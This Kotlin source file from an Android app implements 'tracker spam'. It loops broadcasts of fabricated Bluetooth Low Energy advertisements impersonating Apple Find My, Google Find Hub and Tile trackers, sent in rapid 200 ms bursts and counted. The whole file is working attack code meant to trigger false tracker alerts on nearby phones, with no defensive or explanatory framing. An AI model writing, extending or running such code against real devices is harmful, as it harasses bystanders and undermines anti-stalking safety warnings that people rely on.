package com.droid.dolphy

import android.bluetooth.le.AdvertiseData
import android.os.ParcelUuid
import java.util.Random
import java.util.concurrent.ExecutorService
import java.util.concurrent.Executors

enum class TrackerSpamKind { FINDMY, FINDHUB, TILE }








class TrackerSpam(private val kind: TrackerSpamKind) : Spammer {

    private var blinkRunnable: Runnable? = null
    @Volatile
    private var spamming = false

    private val executor: ExecutorService = Executors.newSingleThreadExecutor()
    private val rand = Random()

    override fun start() {
        executor.execute {
            val advertiser = BluetoothAdvertiser()
            val payloads = when (kind) {
                TrackerSpamKind.FINDMY -> generateFindMyPayloads()
                TrackerSpamKind.FINDHUB -> generateFindHubEids()
                TrackerSpamKind.TILE -> generateTilePayloads()
            }
            if (payloads.isEmpty()) return@execute
            spamming = true
            while (spamming) {
                for (payload in payloads) {
                    if (!spamming) break
                    val data = when (kind) {
                        TrackerSpamKind.FINDMY -> AdvertiseData.Builder()
                            .addManufacturerData(APPLE_COMPANY_ID, payload)
                            .setIncludeTxPowerLevel(false)
                            .setIncludeDeviceName(false)
                            .build()
                        TrackerSpamKind.FINDHUB -> AdvertiseData.Builder()
                            .addServiceData(FINDHUB_UUID, payload)
                            .setIncludeTxPowerLevel(false)
                            .setIncludeDeviceName(false)
                            .build()
                        TrackerSpamKind.TILE -> AdvertiseData.Builder()
                            .addServiceData(TILE_UUID, payload)
                            .setIncludeTxPowerLevel(false)
                            .setIncludeDeviceName(false)
                            .build()
                    }
                    try {
                        advertiser.advertise(data, null, forceLegacy = true)
                        blinkRunnable?.run()
                        BleSpamRuntime.trackSentPackets()
                    } catch (e: Exception) {
                        Helper.log("TrackerSpam[$kind]: ${e.message}")
                    }
                    try {
                        Thread.sleep(BURST_MS)
                    } catch (_: InterruptedException) {
                        spamming = false
                        break
                    }
                    try {
                        advertiser.stopAdvertising()
                    } catch (_: Exception) {
                    }
                    try {
                        Thread.sleep(GAP_MS)
                    } catch (_: InterruptedException) {
                        spamming = false
                        break
                    }
                }
            }
            spamming = false
            try {
                advertiser.stopAdvertising()
            } catch (_: Exception) {
            }
        }
    }

    override fun isSpamming(): Boolean = spamming

    override fun stop() {
        spamming = false
    }

    override fun setBlinkRunnable(blinkRunnable: Runnable?) {
        this.blinkRunnable = blinkRunnable
    }

    override fun getBlinkRunnable(): Runnable? = blinkRunnable

    companion object {
        private const val APPLE_COMPANY_ID = 0x004C
        private const val BURST_MS = 200L
        private const val GAP_MS = 50L

        private val FINDHUB_UUID: ParcelUuid =
            ParcelUuid.fromString("0000FE6F-0000-1000-8000-00805F9B34FB")
        private val TILE_UUID: ParcelUuid =
            ParcelUuid.fromString("0000FEED-0000-1000-8000-00805F9B34FB")


        fun generateFindMyPayloads(): List<ByteArray> = (0..4).map { index ->
            byteArrayOf(
                0x12, 0x19, 0x00,
                (0x10 + index).toByte(), 0xAA.toByte(), 0xBB.toByte(), 0xCC.toByte(),
                0xDD.toByte(), 0xEE.toByte(), 0xFF.toByte(), 0x01,
                0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09,
                0x0A, 0x0B, 0x0C, 0x0D, 0x0E, 0x0F,
                0x00, 0x00,
            )
        }


        fun generateFindHubEids(): List<ByteArray> = (0 until 5).map { index ->
            ByteArray(20) { byteIndex -> (0xE0 + index + byteIndex).toByte() }
        }


        fun generateTilePayloads(): List<ByteArray> = (0 until 5).map { index ->
            byteArrayOf(
                0x02,
                (0xFE - index).toByte(), 0xED.toByte(), (0x01 + index).toByte(), 0x23,
                0x45, 0x67, (0x89 + index).toByte(), 0xAB.toByte(),
                (0xC0 + index).toByte(), 0xDE.toByte(), 0xF0.toByte(), 0x12,
                0x34, 0x56, (0x78 + index).toByte(), 0x9A.toByte(),
            )
        }
    }
}
